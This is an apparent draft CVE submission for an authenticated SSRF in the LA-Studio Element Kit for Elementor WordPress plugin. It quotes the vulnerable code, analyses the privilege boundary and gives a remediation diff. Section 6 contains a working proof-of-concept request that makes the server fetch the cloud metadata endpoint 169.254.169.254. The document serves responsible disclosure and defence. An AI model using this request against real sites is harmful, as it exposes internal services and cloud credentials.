# CVE Submission — LA-Studio Element Kit for Elementor ≤ 1.6.2 — Authenticated (Contributor+) SSRF

> Prepared for submission to a WordPress CNA (Patchstack / WPScan) or MITRE.
> Fill in the **Researcher / credit** and **Timeline** fields before sending.
> Responsible disclosure: notify the vendor and/or submit via Patchstack's
> coordinated program first; withhold public PoC until a fix ships or ~90 days.

---

## 1. Summary

| Field | Value |
|---|---|
| Title | LA-Studio Element Kit for Elementor ≤ 1.6.2 — Authenticated (Contributor+) Server-Side Request Forgery |
| Software | LA-Studio Element Kit for Elementor (WordPress plugin) |
| Slug | `lastudio-element-kit` |
| Vendor | LA-Studio — https://profiles.wordpress.org/choijun/ |
| Plugin page | https://wordpress.org/plugins/lastudio-element-kit/ |
| Affected versions | ≤ 1.6.2 (latest at time of writing) |
| Fixed version | none at time of writing |
| Active installs | ~10,000 |
| Vulnerability type | Server-Side Request Forgery (SSRF) |
| CWE | CWE-918: Server-Side Request Forgery |
| Privileges required | Authenticated — Contributor or higher (`edit_posts`) |
| CVE ID | (to be assigned by the CNA) |
| Researcher / credit | **[Your name or handle — fill in]** |

## 2. CVSS

**Primary: CVSS 3.1 Base 6.4 (Medium)**
`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:L/I:L/A:N`

- AV:N — reachable over HTTP.
- AC:L — deterministic once a `screenshot-proxy` nonce is held.
- PR:L — requires a low-privileged authenticated account (Contributor).
- UI:N — no victim interaction.
- S:C — the vulnerable component (WordPress) is abused to reach other components
  (internal/back-end services outside its own security authority).
- C:L / I:L — attacker reads back-end HTTP responses and can issue GET requests to
  internal endpoints.

**Environmental note:** where the host can reach a cloud metadata service
(e.g. `169.254.169.254`) or internal endpoints returning secrets, confidentiality
rises to High → `…/S:C/C:H/I:N/A:N` = **7.7 (High)**. Rate per the deploying
environment.

## 3. Description

LA-Studio Element Kit's "screenshots" module registers a URL proxy that runs in the
module constructor on any front-end request. When `screenshot_proxy` is present in the
query string and a valid `screenshot-proxy` WordPress nonce is supplied, the plugin
fetches the attacker-supplied `href` URL **server-side** with `wp_remote_get()` and
returns the upstream response body (and Content-Type) to the requester. The URL is not
validated against an allowlist, the SSRF-unsafe `wp_remote_get()` is used instead of
`wp_safe_remote_get()`, and there is no capability check at the sink. Any authenticated
user who can edit a post (Contributor+) can obtain the required nonce and use it to make
the server issue arbitrary GET requests to internal or external hosts, reading the
responses (a full read-SSRF / open proxy).

## 4. Affected component / root cause

File: `includes/modules/screenshots/module.php`

```php
public function __construct() {
    parent::__construct();
    if ( $this->is_screenshot_proxy_mode( $_GET ) ) {           // only a nonce is checked
        echo $this->get_proxy_data( $_GET['href'] );            // fetch + reflect body
        die;
    }
    // ...
}

protected function is_screenshot_proxy_mode( array $query_params ) {
    $is_proxy = isset( $query_params['screenshot_proxy'] );
    if ( $is_proxy ) {
        if ( ! wp_verify_nonce( $query_params['nonce'], self::SCREENSHOT_PROXY_NONCE_ACTION ) ) { // 'screenshot-proxy'
            throw new \Requests_Exception_HTTP_403();
        }
        if ( ! $query_params['href'] ) { throw new \Requests_Exception_HTTP_400(); }
    }
    return $is_proxy;                                            // NO capability check
}

public function get_proxy_data( $url ) {
    $response = wp_remote_get( mb_convert_encoding($url, 'ISO-8859-1', 'UTF-8') ); // no allowlist, not "safe" variant
    if ( is_wp_error( $response ) ) return '';
    $content_type = wp_remote_retrieve_headers( $response )->offsetGet( 'content-type' );
    header( 'content-type: ' . $content_type );                 // reflects upstream content-type
    return wp_remote_retrieve_body( $response );                // reflects upstream body
}
```

Missing controls: (1) no URL/scheme/host allowlist; (2) `wp_remote_get()` instead of
`wp_safe_remote_get()` / no `wp_http_validate_url()` (so loopback and internal IPs are
allowed); (3) no capability check at the sink.

## 5. Privilege boundary (why Contributor+, not unauthenticated)

The `screenshot-proxy` nonce is emitted **only** by the Elementor screenshot render mode:

- `Render_Mode_Screenshot::prepare_render()` outputs it via
  `wp_add_inline_script('ElementorScreenshotConfig', …)` (`render-mode-screenshot.php:122`).
- Elementor's `Render_Mode_Manager::add_current_actions()` calls `prepare_render()` only
  after `get_permissions_callback()` passes; the screenshot mode inherits
  `Render_Mode_Base::get_permissions_callback()` → `Document::is_editable_by_current_user()`
  → `current_user_can( edit_capability )` (`elementor/core/base/document.php:666`).
- A full plugin + Elementor-core sweep shows the `screenshot-proxy` action string exists
  only at the constant, the sink verify, and this create; it is not stored in any
  option/usermeta/transient and no AJAX/REST endpoint returns it.

Therefore only users with post-edit capability (Contributor and above) can obtain the
nonce. A Contributor need only edit their own draft to mint one nonce, then reuse it
(WordPress nonces are not resource-bound; ~12–24 h lifetime) against arbitrary URLs.

## 6. Proof of concept

Preconditions: WordPress with LA-Studio Element Kit ≤ 1.6.2 and Elementor active; an
account with `edit_posts` (Contributor+).

1. As the Contributor, open any post you can edit in the Elementor screenshot render
   mode and read `ElementorScreenshotConfig.nonce` from the page source
   (the `screenshot-proxy` nonce).
2. Issue:
   ```
   GET /?screenshot_proxy=1&nonce=<nonce>&href=http://169.254.169.254/latest/meta-data/
   Host: victim
   Cookie: <your logged-in session>
   ```
3. The server fetches the internal URL and returns its body in the HTTP response
   (Content-Type reflected from upstream) — confirming SSRF with response disclosure.

Verified in a local Docker lab: pointing `href` at an **internal-only** service (no
published port, unreachable from the browser) returned that service's content through
WordPress, and a callback listener recorded the server-originated request. (Local PoC
harness withheld from public disclosure per policy.)

## 7. Impact

- Read access to internal-only HTTP services (admin panels, databases' HTTP frontends,
  metadata endpoints), i.e. crossing the network trust boundary via the server.
- Potential disclosure of cloud instance metadata / credentials where applicable.
- Internal port scanning / service enumeration; SSRF-as-open-proxy.

## 8. Remediation

```diff
--- a/includes/modules/screenshots/module.php
+++ b/includes/modules/screenshots/module.php
@@ get_proxy_data()
-    $response = wp_remote_get( mb_convert_encoding($url, 'ISO-8859-1', 'UTF-8') );
+    $url = mb_convert_encoding( $url, 'ISO-8859-1', 'UTF-8' );
+    // Reject non-HTTP(S) and internal/loopback targets; validate before fetching.
+    if ( ! wp_http_validate_url( $url ) ) {
+        throw new \Requests_Exception_HTTP_400();
+    }
+    // Use the SSRF-aware variant that blocks internal hosts.
+    $response = wp_safe_remote_get( $url );
```

Additionally: enforce a capability check at the sink
(`current_user_can( 'edit_posts' )` at minimum, or restrict to the intended screenshot
workflow), constrain/allowlist the returned Content-Type instead of reflecting the
upstream one, and consider an outbound host allowlist.

## 9. Disclosure timeline (fill in)

| Date | Event |
|---|---|
| YYYY-MM-DD | Vulnerability discovered (local research) |
| YYYY-MM-DD | Reported to vendor / submitted to Patchstack (CNA) |
| YYYY-MM-DD | Vendor acknowledgement |
| YYYY-MM-DD | Fix released |
| YYYY-MM-DD | Public disclosure (after fix or ~90-day grace) |

## 10. References

- CWE-918: https://cwe.mitre.org/data/definitions/918.html
- WordPress HTTP API (`wp_safe_remote_get`, `wp_http_validate_url`):
  https://developer.wordpress.org/reference/functions/wp_safe_remote_get/
- Plugin: https://wordpress.org/plugins/lastudio-element-kit/

## 11. Where to submit

- **Patchstack** (WordPress CNA, coordinates with vendor): https://patchstack.com/database/report
- **WPScan** (CNA): https://wpscan.com/submit-vulnerabilities/ (or security@wpscan.com)
- **MITRE** (direct CVE request): https://cveform.mitre.org/

Submitting through Patchstack or WPScan is recommended: they validate, assign the CVE,
and handle vendor coordination. Do not publish the PoC publicly until the vendor has
patched or the grace period lapses.
